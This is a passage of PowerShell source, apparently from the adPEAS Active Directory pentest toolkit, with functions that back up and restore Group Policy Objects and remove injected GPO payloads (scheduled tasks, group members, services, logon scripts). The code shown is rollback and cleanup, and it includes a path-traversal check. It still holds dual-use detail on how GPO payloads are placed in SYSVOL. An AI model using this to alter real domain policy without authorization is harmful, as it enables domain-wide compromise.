            $hash = [System.BitConverter]::ToString($sha.ComputeHash($bytes)).Replace('-','')
            $out += [PSCustomObject]@{ rel = $rel; base64 = [Convert]::ToBase64String($bytes); sha256 = $hash }
        }
        return ,$out
    }.GetNewClosure()

    $fileArr = @($files)
    $export = [ordered]@{
        adPEASBackupType         = "GPO"
        ExportDate               = (Format-adPEASDate (Get-Date) 'yyyy-MM-dd HH:mm:ss')
        ExportedBy               = "$env:USERDOMAIN\$env:USERNAME"
        gpoName                  = $GPOName
        gpoDN                    = $GPODN
        gpoGuid                  = $GPOGUID
        ad                       = [ordered]@{
            gPCMachineExtensionNames = if ($g) { $g.gPCMachineExtensionNames } else { $null }
            gPCUserExtensionNames    = if ($g) { $g.gPCUserExtensionNames } else { $null }
            versionNumber            = if ($g -and $g.versionNumber) { [int]$g.versionNumber } else { 0 }
            nTSecurityDescriptorSDDL = $sddl
        }
        sysvol                   = $fileArr
    }

    $export | ConvertTo-Json -Depth 10 | Set-Content -Path $Path -Encoding UTF8 -ErrorAction Stop
    return [PSCustomObject]@{ Path = $Path; FileCount = $fileArr.Count }
}

<#
.SYNOPSIS
    Restores a GPO from an Export-GPOState JSON backup: rewrites the SYSVOL tree
    to the snapshot (deleting files that were injected after the backup),
    restores the AD extension attributes and versionNumber, and warns on
    nTSecurityDescriptor drift. Server-side restore only (see -Import notes).
    A backup that names a file outside the GPO's folder is refused as a whole.
#>
function Import-GPOState {
    [CmdletBinding()]
    param(
        [string]$GPODN, [string]$GPOName, [string]$GPOGUID, [string]$Path,
        [System.Management.Automation.PSCredential]$Credential,
        [PSCustomObject]$WriteLocation
    )

    if (-not (Test-Path $Path)) { throw "Backup file not found: $Path" }
    # UTF-8 named, not left to the default: PowerShell 7 writes the export without a byte
    # order mark, which 5.1 would read as ANSI - a non-ASCII file name would be restored
    # under a wrong name, and the real file deleted as added after the backup.
    $backup = Get-Content -Path $Path -Raw -Encoding UTF8 | ConvertFrom-Json
    if ($backup.adPEASBackupType -ne 'GPO') { throw "Not an adPEAS GPO backup file: $Path" }
    if ($backup.gpoGuid -and ($backup.gpoGuid -ne $GPOGUID)) {
        Write-adPEASWarning "[Set-DomainGPO] Backup GUID ($($backup.gpoGuid)) differs from target GPO GUID ($GPOGUID) - restoring onto target anyway"
    }

    # --- SYSVOL restore ---
    $domainName = $Script:LDAPContext.Domain
    $guid = $GPOGUID
    $relTail = if ($WriteLocation -and $WriteLocation.RelativeTail) { $WriteLocation.RelativeTail } else { "$domainName\Policies\$guid" }
    $uncRoot = if ($WriteLocation) { $WriteLocation.UNCRoot } else { $null }
    $backupFiles = @($backup.sysvol)
    $relLookup = @{}
    foreach ($f in $backupFiles) {
        # The backup is a file anybody may have edited, and its paths decide where the restore
        # writes with the operator's rights. Checked before the first write: a restore refused
        # halfway leaves a policy that is neither the old nor the new one. Windows strips
        # trailing spaces and dots from a name, so '.. ' climbs like '..'; a colon names a
        # drive or an alternate data stream. An export writes none of these.
        $rel = [string]$f.rel
        $climbing = @($rel -split '[\\/]' | Where-Object { $_.Trim(' ', '.') -eq '' })
        if ($climbing.Count -gt 0 -or $rel.Contains(':')) {
            throw "The backup names a file outside the GPO's folder: '$rel' - nothing was restored"
        }
        $relLookup[$rel.ToLower()] = $true
    }

    $smb = Invoke-SMBAccess -UNCPath $uncRoot -Description "Restore GPO SYSVOL tree" -ErrorHandling Stop -ScriptBlock {
        param($basePath)
        $root = Join-Path $basePath $relTail
        if (-not (Test-Path $root)) { throw "SYSVOL folder not found: $root" }
        $restored = 0; $deleted = 0; $drift = @()
        $sha = [System.Security.Cryptography.SHA256]::Create()

        foreach ($f in $backupFiles) {
            $dest = Join-Path $root $f.rel
            $destDir = Split-Path $dest -Parent
            if (-not (Test-Path $destDir)) { $null = New-Item -Path $destDir -ItemType Directory -Force }
            if (Test-Path $dest) {
                $curHash = [System.BitConverter]::ToString($sha.ComputeHash([System.IO.File]::ReadAllBytes($dest))).Replace('-','')
                if ($f.sha256 -and $curHash -ne $f.sha256) { $drift += $f.rel }
            }
            [System.IO.File]::WriteAllBytes($dest, [Convert]::FromBase64String($f.base64))
            $restored++
        }

        # Delete files present now but absent from backup (i.e. injected after export)
        Get-ChildItem -Path $root -Recurse -File -ErrorAction SilentlyContinue | ForEach-Object {
            $rel = $_.FullName.Substring($root.Length).TrimStart('\')
            if (-not $relLookup.ContainsKey($rel.ToLower())) {
                Remove-Item -LiteralPath $_.FullName -Force -ErrorAction Stop
                $deleted++
            }
        }

        # Prune now-empty directories (deepest first)
        Get-ChildItem -Path $root -Recurse -Directory -ErrorAction SilentlyContinue |
            Sort-Object { $_.FullName.Length } -Descending | ForEach-Object {
                if (-not (Get-ChildItem -LiteralPath $_.FullName -Force -ErrorAction SilentlyContinue)) {
                    Remove-Item -LiteralPath $_.FullName -Force -ErrorAction SilentlyContinue
                }
            }

        return @{ Success = $true; Restored = $restored; Deleted = $deleted; Drift = $drift }
    }.GetNewClosure()

    if ($smb.Drift -and @($smb.Drift).Count -gt 0) {
        Write-adPEASWarning "[Set-DomainGPO] $(@($smb.Drift).Count) SYSVOL file(s) had been modified after the backup and were overwritten: $(@($smb.Drift) -join ', ')"
    }

    # --- AD attribute restore ---
    $cur = @(Invoke-LDAPSearch -Filter "(distinguishedName=$GPODN)" -Properties @('gPCMachineExtensionNames','gPCUserExtensionNames','versionNumber','nTSecurityDescriptor') -SizeLimit 1)[0]
    foreach ($attr in @('gPCMachineExtensionNames','gPCUserExtensionNames')) {
        $backupVal = $backup.ad.$attr
        $curVal = if ($cur) { $cur.$attr } else { $null }
        if ([string]$curVal -ne [string]$backupVal) {
            $null = Set-GPOAttributeRaw -GPODN $GPODN -Name $attr -Value $backupVal -CurrentlyPresent ([bool]$curVal)
            Write-Log "[Set-DomainGPO] Restored $attr"
        }
    }
    # versionNumber: restore exact prior value
    $curVer = if ($cur -and $cur.versionNumber) { [int]$cur.versionNumber } else { 0 }
    if ($curVer -ne [int]$backup.ad.versionNumber) {
        $null = Set-GPOAttributeRaw -GPODN $GPODN -Name 'versionNumber' -Value ([string][int]$backup.ad.versionNumber)
    }

    # nTSecurityDescriptor: drift-detect only (owner/ACL restore stays a deliberate manual step)
    $sdRestored = $false
    if ($backup.ad.nTSecurityDescriptorSDDL -and $cur -and $cur.nTSecurityDescriptor) {
        try {
            $curSddl = (New-Object System.Security.AccessControl.RawSecurityDescriptor($cur.nTSecurityDescriptor, 0)).GetSddlForm([System.Security.AccessControl.AccessControlSections]::All)
            if ($curSddl -ne $backup.ad.nTSecurityDescriptorSDDL) {
                Write-Warning "[Set-DomainGPO] GPO security descriptor (owner/ACL) differs from the backup. This is NOT auto-restored - revert owner/permission changes explicitly with -GrantRights / Set-DomainObject if needed."
            }
        } catch { }
    }

    return [PSCustomObject]@{
        Operation     = "Import"
        GPO           = $GPOName
        FilesRestored = $smb.Restored
        FilesDeleted  = $smb.Deleted
        SDRestored    = $sdRestored
        Success       = $true
    }
}

<#
.SYNOPSIS
    Surgically removes a single injected GPP payload item (Scheduled Task, Local
    Group member, Service, deployed File, or Firewall rule) from a GPO's SYSVOL
    XML by its name. If the file has no items left it is deleted and the matching
    CSE is stripped from the AD extension attribute. The GPO version is bumped.
.NOTES
    Server-side only: this removes the GPO definition. Effects already applied on
    clients (e.g. a member already added to a local group) are NOT undone.
#>
function Remove-GPOPayloadItem {
    [CmdletBinding()]
    param(
        [string]$GPODN, [string]$GPOName, [string]$GPOGUID,
        [ValidateSet('ScheduledTask','LocalGroupMember','Service','DeployedFile','FirewallRule')]
        [string]$Type,
        [string]$ItemName,           # name= of the item (TaskName/ServiceName/FileName/RuleName); for LocalGroupMember = the local group
        [string]$MemberSID,          # only for LocalGroupMember
        [System.Management.Automation.PSCredential]$Credential,
        [PSCustomObject]$WriteLocation
    )

    $map = (Get-GPOPayloadMap)[$Type]
    $domainName = $Script:LDAPContext.Domain
    $guid = $GPOGUID
    $relTail = if ($WriteLocation -and $WriteLocation.RelativeTail) { $WriteLocation.RelativeTail } else { "$domainName\Policies\$guid" }
    $uncRoot = if ($WriteLocation) { $WriteLocation.UNCRoot } else { $null }
    $rel = $map.Rel
    # Keep $map.Item (the XML tag name, e.g. 'ImmediateTaskV2') out of a local variable:
    # PowerShell variable names are case-insensitive, so $itemName = $map.Item would be the
    # same variable as the $ItemName parameter (the name to remove), which the removal XPath
    # below matches against.
    $targetName = $ItemName
    $memberSidVal = $MemberSID
    $typeVal = $Type
    # Captured script block, not a direct call: GetNewClosure() binds the block below
    # to a new module, which resolves a function name only if it is global.
    $readXml = { param($p) Read-GPOXmlForUpdate -Path $p }

    $smb = Invoke-SMBAccess -UNCPath $uncRoot -Description "Remove GPO payload item" -ErrorHandling Stop -ScriptBlock {
        param($basePath)
        $file = Join-Path $basePath "$relTail\$rel"
        if (-not (Test-Path $file)) { return @{ Success = $false; NotFound = $true } }

        $xml = & $readXml $file
        $removed = 0

        if ($typeVal -eq 'FirewallRule') {
            # Items are inbound/outboundRule under WindowsFirewall/FirewallRules
            $rulesNode = $xml.SelectSingleNode("//FirewallRules")
            if ($rulesNode) {
                @($rulesNode.SelectNodes("*[@name='$targetName']")) | ForEach-Object { [void]$rulesNode.RemoveChild($_); $removed++ }
                $emptyRoot = (@($rulesNode.SelectNodes("*")).Count -eq 0)
            }
        }
        elseif ($typeVal -eq 'LocalGroupMember') {
            # Remove the <Member sid=...>; drop the parent <Group> if it then has no members
            $groupEmpty = $false
            @($xml.SelectNodes("//Group")) | ForEach-Object {
                $grp = $_
                @($grp.SelectNodes(".//Member[@sid='$memberSidVal']")) | ForEach-Object {
                    [void]$_.ParentNode.RemoveChild($_); $removed++
                }
                $remainingMembers = @($grp.SelectNodes(".//Member")).Count
                if ($removed -gt 0 -and $remainingMembers -eq 0) {
                    [void]$grp.ParentNode.RemoveChild($grp)
                }
            }
            $rootNode = $xml.DocumentElement
            $emptyRoot = (@($rootNode.SelectNodes("*")).Count -eq 0)
        }
        else {
            # ScheduledTask / Service / DeployedFile: items are direct children of the doc root
            $rootNode = $xml.DocumentElement
            @($rootNode.SelectNodes("*[@name='$targetName']")) | ForEach-Object { [void]$rootNode.RemoveChild($_); $removed++ }
            $emptyRoot = (@($rootNode.SelectNodes("*")).Count -eq 0)
        }

        if ($removed -eq 0) { return @{ Success = $false; NotMatched = $true } }

        if ($emptyRoot) {
            Remove-Item -LiteralPath $file -Force -ErrorAction Stop
            return @{ Success = $true; Removed = $removed; FileDeleted = $true }
        } else {
            $xml.Save($file)
            return @{ Success = $true; Removed = $removed; FileDeleted = $false }
        }
    }.GetNewClosure()

    if (-not $smb -or -not $smb.Success) {
        if ($smb.NotFound)   { throw "Payload file not found in SYSVOL ($rel) - nothing to remove" }
        if ($smb.NotMatched) { throw "No matching '$Type' item found for: $ItemName" }
        throw "Failed to remove payload item via SMB"
    }

    # If the file is gone, strip the CSE block from the AD extension attribute
    if ($smb.FileDeleted) {
        $cur = @(Invoke-LDAPSearch -Filter "(distinguishedName=$GPODN)" -Properties @($map.Attr) -SizeLimit 1)[0]
        $curExt = if ($cur) { $cur.($map.Attr) } else { $null }
        if ($curExt) {
            $newExt = Remove-GPOCSEBlock -Extensions $curExt -CSEGuid $map.CSE
            if ($newExt -ne $curExt) {
                $null = Set-GPOAttributeRaw -GPODN $GPODN -Name $map.Attr -Value $newExt -CurrentlyPresent $true
                Write-Log "[Set-DomainGPO] Stripped CSE $($map.CSE) from $($map.Attr)"
            }
        }
    }

    # Removal is a change too - bump version so clients re-evaluate
    $incArg = if ($map.Attr -eq 'gPCUserExtensionNames') { @{ IncrementUser = $true } } else { @{ IncrementMachine = $true } }
    $null = Update-GPOVersion -GPODN $GPODN -GPOName $GPOName -Credential $Credential @incArg -WriteLocation $WriteLocation

    return [PSCustomObject]@{ Operation = "Remove$Type"; GPO = $GPOName; ItemsRemoved = $smb.Removed; FileDeleted = $smb.FileDeleted; Success = $true }
}

<#
.SYNOPSIS
    Surgically removes an injected Startup/Logon script: deletes the script file
    and its scripts.ini entry (re-sequencing remaining entries). If the section
    becomes empty the CSE is stripped and (if the ini is empty) it is deleted.
    The GPO version is bumped. Server-side only (see Remove-GPOPayloadItem notes).
#>
function Remove-GPOScriptEntry {
    [CmdletBinding()]
    param(
        [string]$GPODN, [string]$GPOName, [string]$GPOGUID,
        [ValidateSet('Startup','Logon')] [string]$Kind,
        [string]$ScriptName,
        [System.Management.Automation.PSCredential]$Credential,
        [PSCustomObject]$WriteLocation
    )

    $domainName = $Script:LDAPContext.Domain
    $guid = $GPOGUID
    $relTail = if ($WriteLocation -and $WriteLocation.RelativeTail) { $WriteLocation.RelativeTail } else { "$domainName\Policies\$guid" }
    $uncRoot = if ($WriteLocation) { $WriteLocation.UNCRoot } else { $null }
    $side = if ($Kind -eq 'Startup') { 'Machine' } else { 'User' }
    $section = $Kind
    $scriptDir = "$side\Scripts\$Kind"
    $iniRel = "$side\Scripts\scripts.ini"
    $cseGuid = '{40B6664F-4972-11D1-A7CA-0000F87571E3}'
    $attr = if ($Kind -eq 'Startup') { 'gPCMachineExtensionNames' } else { 'gPCUserExtensionNames' }
    $scriptNameVal = $ScriptName
    $sectionVal = $section
    $scriptDirVal = $scriptDir
    $iniRelVal = $iniRel

    $smb = Invoke-SMBAccess -UNCPath $uncRoot -Description "Remove GPO script entry" -ErrorHandling Stop -ScriptBlock {
        param($basePath)
        $gpoBase = Join-Path $basePath $relTail
        $iniPath = Join-Path $gpoBase $iniRelVal
        $scriptFile = Join-Path (Join-Path $gpoBase $scriptDirVal) $scriptNameVal

        $removed = 0
        if (Test-Path $scriptFile) { Remove-Item -LiteralPath $scriptFile -Force -ErrorAction SilentlyContinue }

        $sectionEmpty = $true
        $iniDeleted = $false
        if (Test-Path $iniPath) {
            # Default code page in, as Set-Content writes it out: every script name and parameter
            # left in an ini without a byte order mark keeps its bytes (measured).
            $lines = Get-Content -Path $iniPath
            $result = New-Object System.Collections.Generic.List[string]
            $inTarget = $false
            $kept = New-Object System.Collections.Generic.List[object]   # @{Cmd=..;Param=..} for target section
            $skipParam = $false
            $lastKept = $null
            foreach ($line in $lines) {
                if ($line -match '^\s*\[(.+)\]\s*$') {
                    # flush previous target section before switching
                    if ($inTarget) {
                        $idx = 0
                        foreach ($e in $kept) { $result.Add("${idx}CmdLine=$($e.Cmd)"); $result.Add("${idx}Parameters=$($e.Param)"); $idx++ }
                        if ($kept.Count -gt 0) { $sectionEmpty = $false }
                        $kept.Clear()
                    }
                    $inTarget = ($Matches[1] -ieq $sectionVal)
                    $result.Add($line)
                    continue
                }
                if ($inTarget) {
                    if ($line -match '^\s*(\d+)CmdLine=(.*)$') {
                        $pendingCmd = $Matches[2]
                        if ($pendingCmd.Trim() -ieq $scriptNameVal) { $removed++; $skipParam = $true }
                        else { $kept.Add(@{ Cmd = $pendingCmd; Param = '' }); $skipParam = $false; $lastKept = $kept[$kept.Count-1] }
                    } elseif ($line -match '^\s*(\d+)Parameters=(.*)$') {
                        if (-not $skipParam -and $lastKept) { $lastKept.Param = $Matches[2] }
                    }
                    # target-section content lines are not copied verbatim; rebuilt on flush
                } else {
                    $result.Add($line)
                }
            }
            if ($inTarget) {
                $idx = 0
                foreach ($e in $kept) { $result.Add("${idx}CmdLine=$($e.Cmd)"); $result.Add("${idx}Parameters=$($e.Param)"); $idx++ }
                if ($kept.Count -gt 0) { $sectionEmpty = $false }
            }

            $content = ($result -join "`r`n").Trim()
            if ([string]::IsNullOrWhiteSpace(($content -replace '\[[^\]]*\]',''))) {
                Remove-Item -LiteralPath $iniPath -Force -ErrorAction SilentlyContinue
                $iniDeleted = $true
            } else {
                Set-Content -Path $iniPath -Value $content -Force -ErrorAction Stop
            }
        }

        return @{ Success = ($removed -gt 0 -or $true); Removed = $removed; SectionEmpty = $sectionEmpty; IniDeleted = $iniDeleted }
    }.GetNewClosure()

    if ($smb.Removed -eq 0) {
        Write-adPEASWarning "[Set-DomainGPO] No scripts.ini entry matched '$ScriptName' in [$section] (script file removed if it existed)"
    }

    # Strip CSE if the section is now empty
    if ($smb.SectionEmpty) {
        $cur = @(Invoke-LDAPSearch -Filter "(distinguishedName=$GPODN)" -Properties @($attr) -SizeLimit 1)[0]
        $curExt = if ($cur) { $cur.$attr } else { $null }
        if ($curExt) {
            $newExt = Remove-GPOCSEBlock -Extensions $curExt -CSEGuid $cseGuid
            if ($newExt -ne $curExt) { $null = Set-GPOAttributeRaw -GPODN $GPODN -Name $attr -Value $newExt -CurrentlyPresent $true }
        }
    }

    $incArg = if ($Kind -eq 'Logon') { @{ IncrementUser = $true } } else { @{ IncrementMachine = $true } }
    $null = Update-GPOVersion -GPODN $GPODN -GPOName $GPOName -Credential $Credential @incArg -WriteLocation $WriteLocation

    return [PSCustomObject]@{ Operation = "Remove${Kind}Script"; GPO = $GPOName; ItemsRemoved = $smb.Removed; Success = $true }
}
